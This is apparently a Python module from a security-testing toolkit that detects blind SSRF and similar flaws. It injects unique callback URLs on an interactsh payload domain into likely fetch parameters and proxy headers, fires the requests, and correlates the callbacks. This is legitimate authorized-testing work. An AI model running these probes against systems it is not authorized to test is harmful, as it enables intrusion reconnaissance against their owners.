"""Out-of-band (OOB) interaction testing via interactsh.

Blind vulnerabilities — blind SSRF, blind SQLi, some RCE/XXE — produce no visible
change in the response; the only signal is the target reaching out to a server
*you* control. interactsh (run in the Docker toolbox) gives us that server and a
throwaway payload domain. This module:

  1. builds test requests that embed a **unique marker** per injection point
     (``<marker>.<payload-domain>``) into likely blind-SSRF parameters and a few
     request headers,
  2. fires them at the target, then
  3. correlates any interactions interactsh received back to the exact URL /
     parameter / header that triggered them.

The interactsh process lifecycle lives in :mod:`recon.tools`; the payload
building and correlation here are pure Python (and unit-testable without Docker).
Only ever point this at assets you are authorized to test.
"""

from __future__ import annotations

import secrets
from urllib.parse import parse_qs, urlencode, urlparse, urlunparse

import requests

from .utils import DEFAULT_UA

# Parameters most associated with server-side fetches (blind SSRF surface).
OOB_PARAMS = {
    "url", "uri", "u", "dest", "destination", "redirect", "redirect_uri",
    "redirect_url", "next", "return", "returnurl", "return_url", "continue",
    "path", "data", "reference", "site", "html", "domain", "callback", "feed",
    "host", "to", "out", "dir", "show", "open", "proxy", "fetch", "resource",
    "load", "file", "image", "image_url", "img", "link", "page", "target",
}

# Headers that back-end fetchers / proxies sometimes honour.
OOB_HEADERS = ["X-Forwarded-For", "Forwarded", "True-Client-IP",
               "X-Real-IP", "Referer", "X-Forwarded-Host"]


def _marker(domain: str) -> tuple[str, str]:
    m = secrets.token_hex(4)
    return m, f"{m}.{domain}"


def _candidate_urls(url_intel: dict, cap: int) -> list[str]:
    """SSRF/redirect-class URLs from URL intel (fall back to admin/alive)."""
    cats = (url_intel or {}).get("categories", {}) or {}
    urls = []
    for bucket in ("ssrf", "redirect", "lfi"):
        for item in cats.get(bucket, []):
            u = item.get("url") if isinstance(item, dict) else item
            if u:
                urls.append(u)
    # de-dupe preserving order
    seen, out = set(), []
    for u in urls:
        if u not in seen:
            seen.add(u)
            out.append(u)
    return out[:cap]


def build_targets(payload_domain: str, url_intel: dict, base_url: str | None = None,
                  cap: int = 40) -> list[dict]:
    """Produce injection descriptors with a unique marker each.

    Each target: {marker, vector, test_url, origin_url, param?, header?, headers?}.
    """
    targets: list[dict] = []
    if not payload_domain:
        return targets

    # 1. parameter injections
    for u in _candidate_urls(url_intel, cap):
        try:
            p = urlparse(u)
        except Exception:
            continue
        qs = parse_qs(p.query, keep_blank_values=True)
        injectable = [n for n in qs if n.lower() in OOB_PARAMS]
        if not injectable:
            continue
        for name in injectable:
            if len(targets) >= cap:
                break
            marker, host = _marker(payload_domain)
            newqs = {k: list(v) for k, v in qs.items()}
            newqs[name] = [f"http://{host}/"]
            test_url = urlunparse(p._replace(query=urlencode(newqs, doseq=True)))
            targets.append({"marker": marker, "vector": "param", "param": name,
                            "origin_url": u, "test_url": test_url})

    # 2. header injections against the base URL (a handful)
    if base_url:
        for h in OOB_HEADERS:
            if len(targets) >= cap + len(OOB_HEADERS):
                break
            marker, host = _marker(payload_domain)
            targets.append({"marker": marker, "vector": "header", "header": h,
                            "origin_url": base_url, "test_url": base_url,
                            "headers": {h: host if h in ("X-Forwarded-Host",) else f"http://{host}/"}})
    return targets


def fire(targets: list[dict], session=None, verify: bool = False,
         timeout: float = 6.0) -> int:
    """Send each test request (fire-and-forget). Returns how many were sent."""
    http = session or requests
    sent = 0
    for t in targets:
        try:
            http.get(t["test_url"], timeout=timeout, verify=verify,
                     allow_redirects=False,
                     headers={"User-Agent": DEFAULT_UA, **t.get("headers", {})})
            sent += 1
        except Exception:
            # even a failed/timed-out request can have triggered the OOB callback
            sent += 1
    return sent


def correlate(targets: list[dict], events: list[dict]) -> list[dict]:
    """Match interactsh interactions back to the injection that caused them."""
    by_marker = {t["marker"]: t for t in targets}
    hits = []
    for ev in events or []:
        blob = " ".join(str(ev.get(k, "")) for k in
                        ("full-id", "unique-id", "raw-request", "host", "q-type")).lower()
        for marker, t in by_marker.items():
            if marker.lower() in blob:
                hits.append({
                    "marker": marker,
                    "vector": t["vector"],
                    "where": t.get("param") or t.get("header"),
                    "origin_url": t["origin_url"],
                    "protocol": ev.get("protocol"),
                    "remote_address": ev.get("remote-address") or ev.get("remote_address"),
                    "timestamp": ev.get("timestamp"),
                })
                break
    return hits
